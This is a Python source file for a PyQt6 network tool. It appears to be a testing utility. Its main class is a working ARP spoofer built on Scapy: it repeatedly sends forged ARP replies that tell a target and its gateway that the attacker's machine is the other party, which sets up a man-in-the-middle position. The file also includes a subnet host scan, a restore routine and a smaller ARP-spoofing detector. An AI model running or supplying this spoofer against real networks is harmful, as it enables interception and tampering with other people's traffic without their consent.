"""
ARP Spoofer Module
Implements ARP spoofing/poisoning functionality for network testing.
"""

import threading
import time
from typing import Optional, Callable

try:
    from scapy.all import ARP, Ether, send, get_if_hwaddr, getmacbyip, conf
    SCAPY_AVAILABLE = True
except ImportError:
    SCAPY_AVAILABLE = False

from PyQt6.QtCore import QObject, pyqtSignal


class ARPSpoofer(QObject):
    """ARP Spoofer with threading support."""
    
    status_changed = pyqtSignal(str)
    packet_sent = pyqtSignal(str)
    error_occurred = pyqtSignal(str)
    
    def __init__(self):
        super().__init__()
        self.is_spoofing = False
        self.spoof_thread = None
        self.target_ip = None
        self.gateway_ip = None
        self.interface = None
        self.restore_on_stop = True
    
    def start_spoofing(self, target_ip: str, gateway_ip: str, interface: str):
        """Start ARP spoofing attack."""
        if not SCAPY_AVAILABLE:
            self.error_occurred.emit("Scapy not installed")
            return False
        
        if self.is_spoofing:
            self.status_changed.emit("Already spoofing")
            return False
        
        self.target_ip = target_ip
        self.gateway_ip = gateway_ip
        self.interface = interface
        self.is_spoofing = True
        
        self.status_changed.emit(f"Starting ARP spoof: {target_ip} <-> {gateway_ip}")
        
        # Start spoofing thread
        self.spoof_thread = threading.Thread(
            target=self._spoof_loop,
            daemon=True
        )
        self.spoof_thread.start()
        
        return True
    
    def stop_spoofing(self):
        """Stop ARP spoofing and optionally restore ARP tables."""
        if not self.is_spoofing:
            return
        
        self.is_spoofing = False
        self.status_changed.emit("Stopping ARP spoof...")
        
        if self.spoof_thread and self.spoof_thread.is_alive():
            self.spoof_thread.join(timeout=2.0)
        
        # Restore ARP tables
        if self.restore_on_stop and self.target_ip and self.gateway_ip:
            self._restore_arp()
        
        self.status_changed.emit("ARP spoof stopped")
    
    def _spoof_loop(self):
        """Main ARP spoofing loop."""
        try:
            # Get MAC addresses
            target_mac = self._get_mac(self.target_ip)
            gateway_mac = self._get_mac(self.gateway_ip)
            attacker_mac = get_if_hwaddr(self.interface)
            
            if not target_mac:
                self.error_occurred.emit(f"Could not get MAC for {self.target_ip}")
                self.is_spoofing = False
                return
            
            if not gateway_mac:
                self.error_occurred.emit(f"Could not get MAC for {self.gateway_ip}")
                self.is_spoofing = False
                return
            
            self.status_changed.emit(f"Target MAC: {target_mac}")
            self.status_changed.emit(f"Gateway MAC: {gateway_mac}")
            
            # Create ARP packets
            # Tell target that attacker is gateway
            arp_to_target = ARP(
                op=2,  # is-at
                pdst=self.target_ip,
                hwdst=target_mac,
                psrc=self.gateway_ip,
                hwsrc=attacker_mac
            )
            
            # Tell gateway that attacker is target
            arp_to_gateway = ARP(
                op=2,
                pdst=self.gateway_ip,
                hwdst=gateway_mac,
                psrc=self.target_ip,
                hwsrc=attacker_mac
            )
            
            packet_count = 0
            while self.is_spoofing:
                try:
                    send(arp_to_target, verbose=False, iface=self.interface)
                    send(arp_to_gateway, verbose=False, iface=self.interface)
                    packet_count += 2
                    
                    if packet_count % 10 == 0:
                        self.packet_sent.emit(f"Sent {packet_count} ARP packets")
                    
                    time.sleep(2)  # Send every 2 seconds
                    
                except Exception as e:
                    self.error_occurred.emit(f"Send error: {str(e)}")
                    break
                    
        except Exception as e:
            self.error_occurred.emit(f"Spoof error: {str(e)}")
        finally:
            self.is_spoofing = False
    
    def _get_mac(self, ip: str) -> Optional[str]:
        """Get MAC address for IP."""
        try:
            return getmacbyip(ip)
        except:
            return None
    
    def _restore_arp(self):
        """Restore ARP tables to normal."""
        try:
            target_mac = self._get_mac(self.target_ip)
            gateway_mac = self._get_mac(self.gateway_ip)
            
            if target_mac and gateway_mac:
                # Restore target
                send(ARP(
                    op=2,
                    pdst=self.target_ip,
                    hwdst=target_mac,
                    psrc=self.gateway_ip,
                    hwsrc=gateway_mac
                ), verbose=False, count=5, iface=self.interface)
                
                # Restore gateway
                send(ARP(
                    op=2,
                    pdst=self.gateway_ip,
                    hwdst=gateway_mac,
                    psrc=self.target_ip,
                    hwsrc=target_mac
                ), verbose=False, count=5, iface=self.interface)
                
                self.status_changed.emit("ARP tables restored")
        except Exception as e:
            self.error_occurred.emit(f"Restore error: {str(e)}")
    
    def scan_network(self, network_range: str) -> list:
        """Scan network for active hosts."""
        if not SCAPY_AVAILABLE:
            return []
        
        try:
            from scapy.all import srp, ARP
            
            # Create ARP request packet
            arp = ARP(pdst=network_range)
            ether = Ether(dst="ff:ff:ff:ff:ff:ff")
            packet = ether/arp
            
            # Send and receive
            result = srp(packet, timeout=3, verbose=False)[0]
            
            # Parse results
            hosts = []
            for sent, received in result:
                hosts.append({
                    'ip': received.psrc,
                    'mac': received.hwsrc
                })
            
            return hosts
            
        except Exception as e:
            self.error_occurred.emit(f"Scan error: {str(e)}")
            return []


class ARPMonitor(QObject):
    """Monitor for ARP packets to detect spoofing."""
    
    arp_packet_detected = pyqtSignal(dict)
    spoofing_detected = pyqtSignal(str)
    
    def __init__(self):
        super().__init__()
        self.is_monitoring = False
        self.monitor_thread = None
        self.arp_table = {}  # IP -> MAC mapping
    
    def start_monitoring(self, interface: str):
        """Start monitoring ARP traffic."""
        if self.is_monitoring:
            return
        
        self.is_monitoring = True
        
        self.monitor_thread = threading.Thread(
            target=self._monitor_loop,
            args=(interface,),
            daemon=True
        )
        self.monitor_thread.start()
    
    def stop_monitoring(self):
        """Stop monitoring."""
        self.is_monitoring = False
        if self.monitor_thread and self.monitor_thread.is_alive():
            self.monitor_thread.join(timeout=2.0)
    
    def _monitor_loop(self, interface: str):
        """Monitor ARP packets."""
        from scapy.all import sniff
        
        def arp_handler(packet):
            if not self.is_monitoring:
                return
            
            if packet.haslayer(ARP):
                arp = packet[ARP]
                
                arp_info = {
                    'operation': 'request' if arp.op == 1 else 'reply',
                    'src_ip': arp.psrc,
                    'src_mac': arp.hwsrc,
                    'dst_ip': arp.pdst,
                    'dst_mac': arp.hwdst,
                    'timestamp': time.time()
                }
                
                # Check for spoofing
                if arp.psrc in self.arp_table:
                    if self.arp_table[arp.psrc] != arp.hwsrc:
                        self.spoofing_detected.emit(
                            f"Possible ARP spoofing detected! "
                            f"IP {arp.psrc} changed from {self.arp_table[arp.psrc]} to {arp.hwsrc}"
                        )
                else:
                    self.arp_table[arp.psrc] = arp.hwsrc
                
                self.arp_packet_detected.emit(arp_info)
        
        sniff(
            iface=interface,
            filter="arp",
            prn=arp_handler,
            stop_filter=lambda x: not self.is_monitoring
        )
